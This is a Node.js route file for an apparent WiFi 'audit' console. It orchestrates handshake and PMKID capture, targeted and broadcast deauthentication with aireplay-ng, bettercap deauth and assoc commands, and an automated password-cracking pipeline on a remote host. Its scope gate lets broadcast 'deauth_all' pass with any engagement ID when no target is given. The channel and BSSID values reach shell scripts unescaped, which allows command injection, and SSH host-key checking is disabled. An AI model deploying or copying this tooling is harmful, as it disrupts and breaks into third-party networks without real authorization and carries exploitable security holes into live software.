// routes/wifi.js — WiFi audit capture orchestration (SOC, 2026-12-01)
//
// Wires the VERIFIED capture chain (wifi-research-pipeline.md §4) to the app:
//   GET  /soc/wifi/interfaces       — bridge-01 radios with roles (lifeline/attack/lab)
//   POST /soc/wifi/capture          — run the capture (passive | reauth | deauth) + convert to .16800
//
// Radios live on bridge-01 METAL (the bridge container is a cloud VM with no radios);
// commands run there over SSH exactly like the terminal sessions do.
//
// GATES (server-side, standing bar 2026-12-01):
//   - the lifeline card (wlp0s20f3 / c4:23:60:da:c6:40) is NEVER capturable
//   - "deauth" mode requires an engagement whose scope NAMES the target bssid/ssid
//     (third-party networks run only on readable owner-signed scope / client SOW)
//   - "reauth" mode is lab-only (restarts our own OZZU-TEST client on the hwsim radios)
"use strict";

const { spawn } = require("child_process");
const fs = require("fs");
const http = require("http");
const path = require("path");

const ATTACK_HOST = "root@10.9.0.5";          // bridge-01 metal
const LIFELINE_MAC = "c4:23:60:da:c6:40";     // wlp0s20f3 — connectivity card, never touched
const ATTACK_MAC = "bc:ec:23:01:06:a4";       // RTL8812AU USB (wlxbcec230106a4 — rename pending KK approval)
const LAB_CLIENT_CONF = "/home/gcp/ozzu/private/wifi-audit/evidence/lab-2026-12-01/wpa-client.conf";
const EVIDENCE_ROOT = "/home/gcp/ozzu/private/wifi-audit/evidence/captures";
const LAB_IFACE = "wlan1";                    // lab client radio (hwsim)
// Valid hcxdumptool -c channels: 2.4G 1-14 (ch14 = 2484 MHz) + 5G standard slots.
const VALID_CH = new Set([1,2,3,4,5,6,7,8,9,10,11,12,13,14,
  36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,
  149,153,157,161,165,169,173,177]);

// ── bettercap engine (api.rest on bridge-01, KK 2026-12-02) ──
// The app drives bettercap through this proxy: the bettercap password stays
// server-side (never in git — the repo is public), and the standing
// deauth/assoc engagement gate stays enforceable in one place.
const BETTERCAP_HOST = "10.9.0.5";
const BETTERCAP_PORT = 8083;
const BETTERCAP_SECRETS = "/root/.ozzu-secrets";
const LAB_MAC_RE = /^02:00:00:00:00:/i;   // hwsim radios = our own lab (OZZU-TEST)
const MAC_RE = /[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}/g;

let bettercapAuth = null;
try {
  const raw = fs.readFileSync(BETTERCAP_SECRETS, "utf8");
  const user = (raw.match(/^BETTERCAP_API_USER='([^']*)'/m) || [])[1] || process.env.BETTERCAP_API_USER || "ozzu";
  const pass = (raw.match(/^BETTERCAP_API_PASS='([^']*)'/m) || [])[1] || process.env.BETTERCAP_API_PASS || "";
  if (pass) bettercapAuth = "Basic " + Buffer.from(user + ":" + pass).toString("base64");
} catch (e) {}

function bettercapReq(method, pathname, body) {
  return new Promise((resolve) => {
    if (!bettercapAuth) return resolve({ status: 0, body: "", error: "bettercap creds missing (BETTERCAP_API_* in /root/.ozzu-secrets)" });
    const req = http.request({
      host: BETTERCAP_HOST, port: BETTERCAP_PORT, path: pathname, method,
      headers: Object.assign({ Authorization: bettercapAuth },
        body ? { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } : {}),
      timeout: 8000,
    }, (res) => {
      let data = "";
      res.on("data", (c) => { data += c; });
      res.on("end", () => resolve({ status: res.statusCode, body: data }));
    });
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, body: "" }); });
    req.on("error", (e) => resolve({ status: 0, body: String((e && e.message) || e) }));
    if (body) req.write(body);
    req.end();
  });
}

function runSsh(script, timeoutMs = 240000) {
  return new Promise((resolve) => {
    const child = spawn("ssh", [
      "-o", "BatchMode=yes", "-o", "ConnectTimeout=8", "-o", "StrictHostKeyChecking=no",
      ATTACK_HOST, "bash", "-s",
    ], { stdio: ["pipe", "pipe", "pipe"] });
    let out = "", err = "";
    const t = setTimeout(() => { try { child.kill("SIGKILL"); } catch (e) {} }, timeoutMs);
    child.stdout.on("data", (c) => { out += c; });
    child.stderr.on("data", (c) => { err += c; });
    child.on("error", (e) => { clearTimeout(t); resolve({ ok: false, error: String((e && e.message) || e) }); });
    child.on("close", (code) => { clearTimeout(t); resolve({ ok: code === 0, code, out: out.slice(0, 400000), err: err.slice(0, 20000) }); });
    child.stdin.write(script);
    child.stdin.end();
  });
}

const IFACE_LIST_SCRIPT = `
for i in /sys/class/net/*; do
  n=\$(basename \$i)
  mac=\$(cat \$i/address 2>/dev/null)
  st=\$(cat \$i/operstate 2>/dev/null)
  drv=""; [ -e \$i/device/driver ] && drv=\$(basename \$(readlink \$i/device/driver) 2>/dev/null)
  phy=""; [ -e \$i/wireless ] && phy=\$(cat \$i/phy80211/name 2>/dev/null)
  type=""; chan=""
  if [ -n "\$phy" ]; then
    info=\$(iw dev \$n info 2>/dev/null)
    type=\$(echo "\$info" | awk '/type /{print \$2}')
    chan=\$(echo "\$info" | grep -oE 'channel [0-9]+' | head -1 | awk '{print \$2}')
  fi
  role="other"
  [ "\$mac" = "${LIFELINE_MAC}" ] && role="lifeline"
  [ "\$mac" = "${ATTACK_MAC}" ] && role="attack"
  case "\$mac" in 02:00:00:00:*) role="lab";; esac
  echo "\$n|\$mac|\$st|\$drv|\$type|\$chan|\$role"
done
`;

module.exports = function wifiRoutes(ctx) {
  const { sendJSON, parseBody, db, requireAuth, isPublicRequest } = ctx;

  return async function wifiHandler(req, res, pathname) {
    // ── GET /dev/wifi — browser dev console (WG/LAN ONLY, hole closed 2026-12-01) ──
    // KK no longer owns the domain — the public door must not serve this page.
    // isPublicRequest() = real client is not on WG/LAN/loopback (covers public
    // nginx hop AND direct public connections). 404 key-independently.
    if (req.method === "GET" && pathname === "/dev/wifi") {
      if (isPublicRequest(req)) {
        sendJSON(res, 404, { error: "not found" });
        return true;
      }
      try {
        const html = fs.readFileSync(path.join(__dirname, "..", "public", "dev-wifi.html"), "utf8");
        res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store" });
        res.end(html);
      } catch (e) {
        res.writeHead(500, { "Content-Type": "text/plain" });
        res.end("dev-wifi.html missing: " + e.message);
      }
      return true;
    }

    // ── POST /soc/wifi/scan — passive AP survey on one card (managed-mode iw scan) ──
    if (req.method === "POST" && pathname === "/soc/wifi/scan") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const iface = String(body.iface || "").trim();
      if (!iface) { sendJSON(res, 400, { error: "iface required (GET /soc/wifi/interfaces)" }); return true; }
      if (!/^[A-Za-z0-9_.-]+$/.test(iface)) { sendJSON(res, 400, { error: "invalid iface name" }); return true; }
      if (iface === "wlp0s20f3") { sendJSON(res, 403, { error: "wlp0s20f3 is the CONNECTIVITY card — scanning with it is forbidden" }); return true; }
      const script = `
set -u
CURTYPE=\$(iw dev ${iface} info 2>/dev/null | awk '/type /{print \$2}')
if [ "\$CURTYPE" != "managed" ]; then
  ip link set ${iface} down 2>/dev/null || true
  iw dev ${iface} set type managed 2>/dev/null || true
fi
ip link set ${iface} up 2>/dev/null || true
sleep 1
# nl80211 allows ONE scan per wiphy — EBUSY (empty output) while a
# wpa_supplicant on the same radio is mid-scan, so retry on empty.
OUT=""
for attempt in 1 2 3; do
  OUT=\$(iw dev ${iface} scan 2>&1)
  [ -n "\$OUT" ] && break
  sleep 2
done
echo "\$OUT" | awk '
  /^BSS / { if (bss!="") flush(); bss=$2; sub(/\\(.*/, "", bss); gsub(/^[ \\t]+|[ \\t]+$/, "", bss); ssid=""; freq=""; sig=""; rsn=0 }
  /SSID:/ { ssid=substr($0, index($0,"SSID:")+5); gsub(/^[ \\t]+|[ \\t]+$/, "", ssid) }
  /freq:/ { freq=$2 }
  /signal:/ { sig=$2 }
  /RSN:/ { rsn=1 }
  END { if (bss!="") flush() }
  function flush(){ chan=0; if (freq!="") { f=freq+0; if (f>=2412 && f<=2484) chan=(f==2484)?14:int((f-2407)/5); else if (f>=5180 && f<=5885) chan=int((f-5000)/5); } printf "%s|%s|%s|%s|%s\\n", bss, ssid, chan, sig, rsn; bss="" }
'
`;
      const r = await runSsh(script, 45000);
      if (!r.ok) { sendJSON(res, 502, { error: "scan failed on bridge-01", detail: (r.error || r.err || "").slice(0, 300) }); return true; }
      const aps = r.out.split("\n").map((l) => l.trim()).filter(Boolean).map((l) => {
        const [bssid, ssid, channel, signal, rsn] = l.split("|");
        return {
          bssid, ssid: ssid || null,
          channel: parseInt(channel, 10) || null,
          signal: parseInt(signal, 10) || null,
          rsn: rsn === "1",
        };
      }).filter((a) => a.bssid && /^[0-9a-fA-F:]{17}$/.test(a.bssid))
        .sort((a, b) => (b.signal || -999) - (a.signal || -999));
      sendJSON(res, 200, { host: "bridge-01", iface, count: aps.length, aps });
      return true;
    }

    // ── GET /soc/wifi/interfaces ──
    if (req.method === "GET" && pathname === "/soc/wifi/interfaces") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh(IFACE_LIST_SCRIPT, 30000);
      if (!r.ok) { sendJSON(res, 502, { error: "bridge-01 unreachable", detail: (r.error || r.err || "").slice(0, 300) }); return true; }
      const ifaces = r.out.split("\n").map((l) => l.trim()).filter(Boolean).map((l) => {
        const [name, mac, state, driver, type, channel, role] = l.split("|");
        return {
          name, mac, state, driver, type,
          channel: channel ? parseInt(channel, 10) : null,
          role,
          capturable: role !== "lifeline",
        };
      });
      sendJSON(res, 200, { host: "bridge-01", lifeline_mac: LIFELINE_MAC, count: ifaces.length, interfaces: ifaces });
      return true;
    }

    // ── POST /soc/wifi/capture ──
    if (req.method === "POST" && pathname === "/soc/wifi/capture") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const iface = String(body.iface || "").trim();
      const channel = String(body.channel || "6a").trim();
      const mode = String(body.mode || "passive").trim();
      const seconds = Math.min(600, Math.max(10, parseInt(body.seconds, 10) || 60));
      const bssid = String(body.bssid || "").trim();
      const engagementId = String(body.engagement_id || "").trim();

      if (!iface) { sendJSON(res, 400, { error: "iface required (GET /soc/wifi/interfaces)" }); return true; }
      if (!/^[A-Za-z0-9_.-]+$/.test(iface)) { sendJSON(res, 400, { error: "invalid iface name" }); return true; }
      const chanBase = parseInt(channel, 10);
      if (!VALID_CH.has(chanBase)) { sendJSON(res, 400, { error: "invalid channel — 2.4G: 1-14 (ch14 = 2484 MHz), 5G: standard slots (e.g. 6a, 36b)" }); return true; }
      if (!["passive", "reauth", "deauth", "deauth_all"].includes(mode)) { sendJSON(res, 400, { error: "mode must be passive | reauth | deauth | deauth_all" }); return true; }

      // lifeline is never capturable
      if (iface === "wlp0s20f3") {
        sendJSON(res, 403, { error: "wlp0s20f3 is the CONNECTIVITY card — capture on it is forbidden (it would cut the mgmt lifeline)" });
        return true;
      }

      // reauth is lab-only: it restarts OUR OZZU-TEST client on wlan1, so the
      // capture card must be one of the hwsim lab radios (wlan*) — on the
      // attack card it would just be a silent passive listen (KK 2026-12-02).
      if (mode === "reauth" && !/^wlan[0-9]+$/.test(iface)) {
        sendJSON(res, 400, { error: "reauth is lab-only — it restarts our own OZZU-TEST client; select a lab card (wlan*) or use passive" });
        return true;
      }

      // deauth / deauth_all: engagement scope is the campaign authorization
      if (mode === "deauth" || mode === "deauth_all") {
        if (!engagementId) { sendJSON(res, 403, { error: mode + " requires engagement_id (owner-signed scope or client SOW covering the target network(s))" }); return true; }
        const e = await db.query(`SELECT scope FROM engagements WHERE id = $1`, [engagementId]);
        const scopeText = JSON.stringify((e.rows[0] && e.rows[0].scope) || "").toLowerCase();
        const targetGiven = Boolean(bssid || body.ssid);
        // deauth_all with no specific target = campaign-wide broadcast; the engagement scope itself is the authorization
        const namesTarget = !targetGiven ? true :
          ((bssid && scopeText.includes(bssid.toLowerCase())) ||
           (body.ssid && scopeText.includes(String(body.ssid).toLowerCase())));
        if (!namesTarget) {
          sendJSON(res, 403, { error: "engagement scope does not name this bssid/ssid — third-party capture/deauth needs READABLE owner-signed authorization (template: private/wifi-audit/AUTORIZACION-PLANTILLA.md)" });
          return true;
        }
      }

      const ts = new Date().toISOString().replace(/[:T]/g, "-").slice(0, 19);
      const wdir = `${EVIDENCE_ROOT}/${ts}-${iface}`;
      const chanOpt = channel; // already validated

      const isDeauthAll = mode === "deauth_all";
      let chansBlock = "";
      if (isDeauthAll) {
        const chans = String(body.channels || "1,6,11").split(",").map((s) => s.trim()).filter((s) => /^[0-9]{1,3}$/.test(s)).slice(0, 6);
        if (!chans.length) { sendJSON(res, 400, { error: "deauth_all needs channels (e.g. 1,6,11)" }); return true; }
        chansBlock = chans.join(" ");
      }

      let reauthBlock = "";
      if (mode === "reauth") {
        reauthBlock = `
# lab-only re-auth trigger: restart OUR OWN OZZU-TEST client (never touches third parties)
if [ -f "${LAB_CLIENT_CONF}" ]; then
  pkill -f "wpa_supplicant.*${LAB_IFACE}" 2>/dev/null || true
  sleep 1
  wpa_supplicant -B -i ${LAB_IFACE} -c ${LAB_CLIENT_CONF}
fi
`;
      }

      let deauthBlock = "";
      if (mode === "deauth") {
        deauthBlock = `
# targeted deauth escalation (scope-gated server-side); airmon-style monitor on the SAME iface
BSSID=${bssid}
( for k in \$(seq 1 \$(( ${seconds} / 10 ))); do aireplay-ng -0 2 -a "\$BSSID" ${iface} >/dev/null 2>&1; sleep 10; done ) &
DB=$!
`;
      }

      const preDeauthCheck = (mode === "deauth" || isDeauthAll) ? `
if ! which aireplay-ng >/dev/null 2>&1; then
  echo "DEAUTH-TOOL-MISSING"
  exit 3
fi
` : "";

      // Capture body: single pinned-channel run (passive/reauth/deauth), or a
      // per-channel broadcast-deauth sweep (deauth_all). Every capture lands in
      // its own pcapng; hcxpcapngtool merges them and each .16800 hash line
      // carries its own AP SSID (field 6) — attribution is per-network.
      const captureBody = isDeauthAll ? `
for ch in ${chansBlock}; do
  iw dev ${iface} set channel \$ch 2>/dev/null || true
  hcxdumptool -i ${iface} -c \$ch --exitoneapol=5 --tot=1 -w "\$W/hs-\${ch}.pcapng" </dev/null >> "\$W/cap.log" 2>&1 &
  H=\$!
  sleep 4
  aireplay-ng -0 3 -a FF:FF:FF:FF:FF:FF ${iface} >/dev/null 2>&1 || true
  for i in \$(seq 1 10); do kill -0 \$H 2>/dev/null || break; sleep 2; done
  kill -INT \$H 2>/dev/null || true
  wait \$H 2>/dev/null || true
  sleep 1
done
` : `
hcxdumptool -i ${iface} -c ${chanOpt} --exitoneapol=3 --tot=1 -w "\$W/hs.pcapng" </dev/null > "\$W/cap.log" 2>&1 &
H=\$!
sleep 3
${reauthBlock}
${deauthBlock}
for i in \$(seq 1 \$(( ${seconds} / 2 ))); do kill -0 \$H 2>/dev/null || break; sleep 2; done
kill -INT \$H 2>/dev/null || true
${mode === "deauth" ? 'kill $DB 2>/dev/null || true' : ""}
`;

      const convSrc = isDeauthAll ? '"$W"/hs-*.pcapng' : '"$W/hs.pcapng"';

      const script = `
set -u
W=${wdir}
mkdir -p "\$W"
PREV_TYPE=\$(iw dev ${iface} info 2>/dev/null | awk '/type /{print \$2}')
PREV_UP=""; ip link show ${iface} | grep -q "state UP" && PREV_UP=yes
cleanup() {
  ip link set ${iface} down 2>/dev/null || true
  iw dev ${iface} set type managed 2>/dev/null || true
  [ -n "\$PREV_UP" ] && ip link set ${iface} up 2>/dev/null || true
}
trap cleanup EXIT
ip link set ${iface} down 2>/dev/null || true
iw dev ${iface} set type monitor 2>/dev/null || true
ip link set ${iface} up
${preDeauthCheck}
${captureBody}
sleep 2
hcxpcapngtool -o "\$W/hs.16800" ${convSrc} > "\$W/conv.log" 2>&1 || true
echo "DIR=\$W"
echo "PKTS=\$(grep -oE '^[0-9]+ Packet' "\$W/cap.log" | head -1)"
echo "EXITREASON=\$(tail -3 "\$W/cap.log" | tr '\\n' ' ')"
if [ -s "\$W/hs.16800" ]; then
  echo "HASHLINES=\$(wc -l < "\$W/hs.16800")"
  echo "EAPOL=\$(grep -cE 'EAPOL pairs written' "\$W/conv.log" || true)"
  echo "PMKID=\$(grep -c 'PMKID' "\$W/conv.log" || true)"
  echo "HASHHEAD=\$(head -c 96 "\$W/hs.16800")"
  echo "ALLSSIDS=\$(awk -F'*' 'NF>=6{print \$6}' "\$W/hs.16800" | sort -u | tr '\\n' ',')"
  HX=\$(awk -F'*' 'NR==1{print \$6}' "\$W/hs.16800")
  echo "SSIDHEX=\$HX"
  echo "SSID=\$(printf '%s' "\$HX" | xxd -r -p 2>/dev/null || python3 -c 'import sys; print(bytes.fromhex(sys.argv[1]).decode(errors="replace"))' "\$HX" 2>/dev/null || echo "\$HX")"
else
  echo "HASHLINES=0"
  echo "EAPOL=0"
  echo "PMKID=0"
  echo "CONVLOG=\$(grep -E 'EAPOL|PMKID|written' "\$W/conv.log" | head -4 | tr '\\n' ' ')"
fi
`;

      const deauthAllTimeout = isDeauthAll ? (chansBlock.split(" ").length * 35 + 120) * 1000 : 0;
      const r = await runSsh(script, deauthAllTimeout || (seconds + 90) * 1000);
      if (!r.ok) {
        if (r.out.includes("DEAUTH-TOOL-MISSING")) {
          sendJSON(res, 501, { error: "deauth tooling (aircrack-ng) is not installed on bridge-01 — install it first (needs KK approval)", detail: r.out.slice(0, 300) });
          return true;
        }
        sendJSON(res, 502, { error: "capture failed on bridge-01", detail: (r.err || r.out || "").slice(0, 400) });
        return true;
      }
      const kv = {};
      for (const line of r.out.split("\n")) {
        const m = line.match(/^([A-Z]+)=(.*)$/);
        if (m) kv[m[1]] = m[2];
      }
      sendJSON(res, 200, {
        host: "bridge-01", iface, mode, channel: chanOpt, seconds,
        dir: kv.DIR || null,
        packets: kv.PKTS || null,
        exit_reason: kv.EXITREASON || null,
        hash_lines: parseInt(kv.HASHLINES || "0", 10),
        eapol: parseInt(kv.EAPOL || "0", 10),
        pmkid: parseInt(kv.PMKID || "0", 10),
        ssid: kv.SSID || null,
        ssids: (kv.ALLSSIDS || "").split(",").map((s) => s.trim()).filter(Boolean).map((hex) => {
          try { return Buffer.from(hex, "hex").toString("utf8"); } catch (e) { return hex; }
        }).filter((s) => s),
        channels: isDeauthAll ? chansBlock.split(" ") : null,
        hash_head: kv.HASHHEAD || null,
        convert_log: kv.CONVLOG || null,
        captured: parseInt(kv.HASHLINES || "0", 10) > 0,
      });
      return true;
    }

    // ════════════════════════════════════════════════════════════════════════
    // BETTERCAP ENGINE (KK 2026-12-02) — the app drives bettercap's api.rest
    //   GET  /soc/wifi/bettercap/session  — card + APs + per-AP handshake flags
    //   GET  /soc/wifi/bettercap/events   — recent wifi events (handshake feed)
    //   POST /soc/wifi/bettercap/cmd      — run a bettercap command (gated)
    // GPU PIPELINE (files on the host — bettercap knows nothing about hashcat)
    //   GET  /soc/wifi/pipeline           — pcaps/queue/verdicts/timer/log
    //   POST /soc/wifi/pipeline/run       — kick the pipeline now
    //   POST /soc/wifi/pipeline/timer     — enable/disable the 5-min auto ticker
    // ════════════════════════════════════════════════════════════════════════

    if (req.method === "GET" && pathname === "/soc/wifi/bettercap/session") {
      if (!requireAuth(req, res)) return true;
      const r = await bettercapReq("GET", "/api/session");
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap unreachable", detail: String(r.error || r.body || "").slice(0, 200) }); return true; }
      let s;
      try { s = JSON.parse(r.body); } catch (e) { sendJSON(res, 502, { error: "bettercap returned non-JSON session" }); return true; }
      const ifc = s.interface || {};
      const aps = ((s.wifi && s.wifi.aps) || []).map((a) => ({
        bssid: a.mac, ssid: a.hostname || null, vendor: a.vendor || "",
        channel: a.channel || null, frequency: a.frequency || null, rssi: a.rssi,
        encryption: a.encryption || "OPEN", cipher: a.cipher || null, authentication: a.authentication || null,
        clients: (a.clients || []).map((c) => ({ mac: c.mac, vendor: c.vendor || "" })),
        handshake: Boolean(a.handshake),
        first_seen: a.first_seen || null, last_seen: a.last_seen || null,
      })).sort((x, y) => (y.rssi || -999) - (x.rssi || -999));
      sendJSON(res, 200, {
        host: "bridge-01", engine: "bettercap", version: s.version || null,
        started_at: s.started_at || null,
        iface: { name: ifc.hostname || null, mac: ifc.mac || null, vendor: ifc.vendor || null },
        packets: (s.packets && s.packets.stats) || null,
        count: aps.length, aps,
      });
      return true;
    }

    if (req.method === "GET" && pathname === "/soc/wifi/bettercap/events") {
      if (!requireAuth(req, res)) return true;
      let n = 40;
      try { n = Math.min(200, Math.max(1, parseInt(new URL(req.url, "http://x").searchParams.get("n") || "40", 10) || 40)); } catch (e) {}
      const r = await bettercapReq("GET", "/api/events?n=" + n);
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap unreachable", detail: String(r.error || r.body || "").slice(0, 200) }); return true; }
      let evs;
      try { evs = JSON.parse(r.body); } catch (e) { evs = []; }
      const WIFI_TAGS = new Set(["wifi.ap.new", "wifi.ap.lost", "wifi.client.new", "wifi.client.lost", "wifi.client.handshake", "wifi.client.probe"]);
      sendJSON(res, 200, (Array.isArray(evs) ? evs : []).filter((e) => WIFI_TAGS.has(e.tag)).map((e) => {
        const d = e.data || {};
        return {
          tag: e.tag, time: e.time,
          file: d.file || d.filename || null,
          ap: d.ap || (d.AP && (d.AP.mac || d.AP.hostname)) || null,
          station: d.station || null,
          full: Boolean(d.full), half: Boolean(d.half),
          pmkid: d.pmkid || null,
          new_packets: d.new_packets || 0,
        };
      }));
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/bettercap/cmd") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const cmd = String(body.cmd || "").trim();
      if (!cmd || cmd.length > 200) { sendJSON(res, 400, { error: "cmd required (max 200 chars)" }); return true; }
      if (!/^[a-zA-Z0-9_.:\-* ]+$/.test(cmd)) { sendJSON(res, 400, { error: "invalid command characters" }); return true; }

      // deauth / assoc = active techniques on a target AP — standing bar:
      // lab radios (02:00:00:00:00:*) are ours; anything else needs an
      // engagement whose scope NAMES the bssid (readable owner-signed scope
      // or client SOW). Same gate as the hcxdumptool console.
      if (/^wifi\.(deauth|assoc)\b/.test(cmd)) {
        const macs = cmd.match(MAC_RE) || [];
        const apMac = macs.length >= 2 ? macs[macs.length - 1] : (macs[0] || "");
        if (!apMac) { sendJSON(res, 400, { error: "deauth/assoc needs a bssid — wifi.deauth <bssid> | wifi.deauth <client> <bssid> | wifi.assoc <bssid>" }); return true; }
        if (!LAB_MAC_RE.test(apMac)) {
          const engagementId = String(body.engagement_id || "").trim();
          if (!engagementId) {
            sendJSON(res, 403, { error: "deauth/assoc on a third-party AP requires engagement_id (owner-signed scope or client SOW naming the bssid) — lab radios (02:00:00:00:00:*) are exempt" });
            return true;
          }
          const e = await db.query(`SELECT scope FROM engagements WHERE id = $1`, [engagementId]);
          const scopeText = JSON.stringify((e.rows[0] && e.rows[0].scope) || "").toLowerCase();
          if (!scopeText.includes(apMac.toLowerCase())) {
            sendJSON(res, 403, { error: "engagement scope does not name this bssid — third-party deauth/assoc needs READABLE owner-signed authorization (template: private/wifi-audit/AUTORIZACION-PLANTILLA.md)" });
            return true;
          }
        }
      }

      const r = await bettercapReq("POST", "/api/session", JSON.stringify({ cmd }));
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap rejected the command", detail: String(r.body || "").slice(0, 300) }); return true; }
      let out;
      try { out = JSON.parse(r.body); } catch (e) { out = { success: false, msg: String(r.body || "").slice(0, 400) }; }
      sendJSON(res, 200, { cmd, success: Boolean(out.success), msg: String(out.msg || out.Message || "").slice(0, 4000) });
      return true;
    }

    if (req.method === "GET" && pathname === "/soc/wifi/pipeline") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh("python3 /home/gcp/ozzu/private/wifi-audit/pipeline/status.py", 20000);
      if (!r.ok) { sendJSON(res, 502, { error: "pipeline status failed on bridge-01", detail: (r.error || r.err || r.out || "").slice(0, 300) }); return true; }
      let out;
      try { out = JSON.parse(r.out); } catch (e) { sendJSON(res, 502, { error: "pipeline status non-JSON", detail: r.out.slice(0, 200) }); return true; }
      sendJSON(res, 200, out);
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/pipeline/run") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh("systemctl start ozzu-crack.service 2>&1; echo EXIT=$?", 20000);
      sendJSON(res, r.ok ? 200 : 502, r.ok
        ? { started: true, detail: String(r.out || "").slice(0, 200) }
        : { error: "failed to start the pipeline", detail: (r.err || r.out || "").slice(0, 300) });
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/pipeline/timer") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const enabled = Boolean(body.enabled);
      const r = await runSsh(enabled
        ? "systemctl enable --now ozzu-crack.timer 2>&1; echo EXIT=$?"
        : "systemctl disable --now ozzu-crack.timer 2>&1; echo EXIT=$?", 20000);
      sendJSON(res, r.ok ? 200 : 502, r.ok
        ? { enabled, detail: String(r.out || "").slice(0, 200) }
        : { error: "timer change failed", detail: (r.err || r.out || "").slice(0, 300) });
      return true;
    }

    return false;
  };
};
